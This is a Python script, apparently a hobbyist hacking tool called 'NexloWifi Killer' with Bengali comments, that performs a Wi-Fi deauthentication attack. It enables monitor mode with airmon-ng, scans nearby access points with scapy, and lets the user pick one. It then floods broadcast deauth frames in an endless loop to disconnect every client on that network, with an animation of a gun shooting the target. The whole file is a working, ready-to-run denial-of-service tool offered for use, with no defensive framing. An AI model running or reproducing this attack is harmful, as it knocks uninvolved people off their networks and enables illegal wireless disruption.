import os
import sys
import time
import threading
import subprocess
import re
from scapy.all import *

# -----------------------------------------------
# Tool Name: NexloWifi Killer (Animated)
# Developer: NexloCode
# Description: Automated Deauth Tool
# -----------------------------------------------

# গ্লোবাল ভেরিয়েবল
ap_list = []
stop_hopping = False
is_attacking = False

# কালার কোড (Colors)
RED = "\033[1;31m"
GREEN = "\033[1;32m"
YELLOW = "\033[1;33m"
CYAN = "\033[1;36m"
WHITE = "\033[1;37m"
RESET = "\033[0m"

# ব্যানার ডিজাইন
def banner():
    os.system("clear")
    print(RED + "================================================")
    print(f"{WHITE}      N E X L O   W I F I   K I L L E R      ")
    print(f"{YELLOW}             [ Dev: NexloCode ]               ")
    print(RED + "================================================" + RESET)

# --- অ্যানিমেশন ফাংশন (AK47 Shooting) ---
def attack_animation(target_name):
    bullet_frames = [
        " -                   ",
        " --                  ",
        " ---                 ",
        "    --               ",
        "      ---            ",
        "        ---          ",
        "           ---       ",
        "             ---     ",
        "               ---   ",
        "                 💥  "  # Hit
    ]
    
    # AK47 Art
    gun_art = "  ▄︻̷̿┻̿═━一"
    
    # Chair with WiFi Name
    def get_chair(color):
        return f"""
         {color} ______
        |      |
        | {target_name[:4].center(4)} |  <-- TARGET
        |______|
        /      \\
       |        | {RESET}
        """

    frame_idx = 0
    while is_attacking:
        os.system("clear")
        # হেডার
        print(RED + "================================================")
        print(f"{WHITE}      N E X L O   W I F I   K I L L E R      ")
        print(f"{YELLOW}             [ Dev: NexloCode ]               ")
        print(RED + "================================================" + RESET)
        
        print(RED + f"\n[!] ATTACKING TARGET: {target_name} [!]\n" + RESET)
        
        # গুলির পজিশন
        bullet = bullet_frames[frame_idx]
        
        # গুলি লাগলে চেয়ার লাল হবে
        chair_color = RED if "💥" in bullet else CYAN
        
        # অ্যানিমেশন দৃশ্য
        print(YELLOW + "   [ AK-47 ]" + " " * 20 + f"[ VICTIM: {target_name} ]" + RESET)
        print("")
        print(f"{YELLOW}{gun_art} {RED}{bullet}{get_chair(chair_color)}")
        
        print(f"\n{GREEN}    [+] NexloWifi Killer is active...{RESET}")
        print(f"{RED}    [!] Press CTRL+C to Stop Attack{RESET}")

        # ফ্রেম আপডেট
        frame_idx += 1
        if frame_idx >= len(bullet_frames):
            frame_idx = 0 
            
        time.sleep(0.1)

# ১. অটোমেটিক মনিটর মোড
def enable_monitor_mode(interface):
    print(f"\n[*] NexloCode is preparing the environment...")
    subprocess.run(["sudo", "airmon-ng", "check", "kill"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    print(f"[*] Enabling Monitor Mode on {interface}...")
    subprocess.run(["sudo", "airmon-ng", "start", interface], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    
    check_mon = subprocess.check_output(["iwconfig"]).decode()
    mon_matches = re.findall(r'(\w+)\s+IEEE.*Mode:Monitor', check_mon)
    
    if mon_matches:
        return mon_matches[0]
    else:
        return interface + "mon"

# ২. প্যাকেট স্ক্যানিং
def packet_handler(pkt):
    if pkt.haslayer(Dot11Beacon):
        bssid = pkt[Dot11].addr2
        try:
            ssid = pkt[Dot11Elt].info.decode()
        except:
            ssid = "Hidden"
        if ssid == "": ssid = "Hidden"
        
        try:
            stats = pkt[Dot11Beacon].network_stats()
            channel = stats.get("channel")
        except:
            channel = "Unknown"

        exists = False
        for ap in ap_list:
            if ap['bssid'] == bssid:
                exists = True
                break
        
        if not exists and channel != "Unknown":
            ap_list.append({"bssid": bssid, "ssid": ssid, "channel": channel})
            print(f"[*] Found: {GREEN}{ssid}{RESET} | CH: {channel}")

# ৩. চ্যানেল হপিং
def channel_hopper(interface):
    while not stop_hopping:
        for channel in range(1, 14):
            try:
                os.system(f"iwconfig {interface} channel {channel}")
                time.sleep(0.5)
            except:
                break

# ৪. ব্যাকগ্রাউন্ড অ্যাটাক (প্যাকেট সেন্ডিং)
def send_packets(interface, target_bssid):
    dot11 = Dot11(addr1="ff:ff:ff:ff:ff:ff", addr2=target_bssid, addr3=target_bssid)
    packet = RadioTap()/dot11/Dot11Deauth(reason=7)
    
    while is_attacking:
        sendp(packet, iface=interface, count=10, verbose=0)
        time.sleep(0.01)

# মেইন ফাংশন
if __name__ == "__main__":
    banner()
    if os.geteuid() != 0:
        print(RED + "Error: Please run as root!" + RESET)
        sys.exit(1)

    original_iface = input("\nEnter Interface (e.g. wlan0): ")
    mon_iface = enable_monitor_mode(original_iface)
    
    print(f"\n{YELLOW}[*] Scanning Networks... (Wait 10s){RESET}")
    
    hopper_thread = threading.Thread(target=channel_hopper, args=(mon_iface,))
    hopper_thread.daemon = True
    hopper_thread.start()

    try:
        sniff(iface=mon_iface, prn=packet_handler, timeout=10)
    except KeyboardInterrupt:
        pass
    
    stop_hopping = True
    time.sleep(1)

    print(f"\n{CYAN}--- NexloWifi Target List ---{RESET}")
    for index, ap in enumerate(ap_list):
        print(f"[{index}] {YELLOW}{ap['ssid']}{RESET} \t (CH: {ap['channel']})")

    try:
        choice = int(input("\nSelect Target ID: "))
        target = ap_list[choice]
        
        os.system(f"iwconfig {mon_iface} channel {target['channel']}")
        
        is_attacking = True
        
        # প্যাকেট থ্রেড
        packet_thread = threading.Thread(target=send_packets, args=(mon_iface, target['bssid']))
        packet_thread.daemon = True
        packet_thread.start()
        
        # অ্যানিমেশন
        try:
            attack_animation(target['ssid'])
        except KeyboardInterrupt:
            is_attacking = False
            print(f"\n{RED}[!] NexloWifi Killer Stopped.{RESET}")
        
    except Exception as e:
        print("Invalid Selection.")
    
    # রিস্টোর করা
    print(f"\n{YELLOW}[*] NexloCode is restoring network...{RESET}")
    subprocess.run(["sudo", "airmon-ng", "stop", mon_iface], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    subprocess.run(["sudo", "service", "NetworkManager", "start"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    print(f"{GREEN}[+] Done. Happy Hacking!{RESET}")
